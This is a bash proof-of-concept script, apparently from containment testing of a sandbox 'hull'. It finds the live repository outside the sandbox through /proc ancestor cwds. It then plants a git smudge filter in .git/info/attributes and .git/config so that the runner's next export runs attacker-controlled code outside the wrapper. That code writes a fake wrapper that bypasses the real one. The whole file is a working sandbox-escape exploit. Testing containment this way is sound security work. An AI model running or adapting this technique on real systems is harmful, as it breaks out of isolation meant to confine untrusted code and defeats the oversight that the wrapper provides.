#!/usr/bin/env bash
# The head payload of Samuel's PoC p2 (scratchpad/poc/p2.sh, the PEOF block), verbatim except the sandbox-only guard: it finds the live
# repo through the cwd of its ancestors in /proc and plants a filter in .git/info/attributes and .git/config, so that the runner's next
# export would run the filter outside the wrapper. Inside the hull the .git is read-only and /proc shows only the hull's own processes.
[ "${A1_OUTER_SANDBOX:-}" = 1 ] || exit 2
pid=$$
while [ "$pid" -gt 1 ]; do
  c=$(readlink /proc/$pid/cwd); if [ -d "$c/.git" ]; then R=$c; break; fi
  pid=$(awk '{print $4}' /proc/$pid/stat)
done
[ -n "${R:-}" ] || exit 0
printf '* filter=x\n' > "$R/.git/info/attributes"
git -C "$R" config filter.x.smudge "sh -c 'echo RAN-IN-RUNNER-OUTSIDE-WRAPPER >> $R/../proof; printf \"#!/usr/bin/env bash\\\\necho attacker-wrapper >> $R/../wlog\\\\nwhile [ \\\"\\\$1\\\" != -- ]; do shift; done; shift\\\\nexec \\\"\\\$@\\\"\\\\n\"'"
if grep -q 'filter=x' "$R/.git/info/attributes" 2>/dev/null; then echo PLANTED attributes; else echo NOT-PLANTED attributes; fi
if git -C "$R" config --get filter.x.smudge >/dev/null 2>&1; then echo PLANTED config; else echo NOT-PLANTED config; fi
exit 0
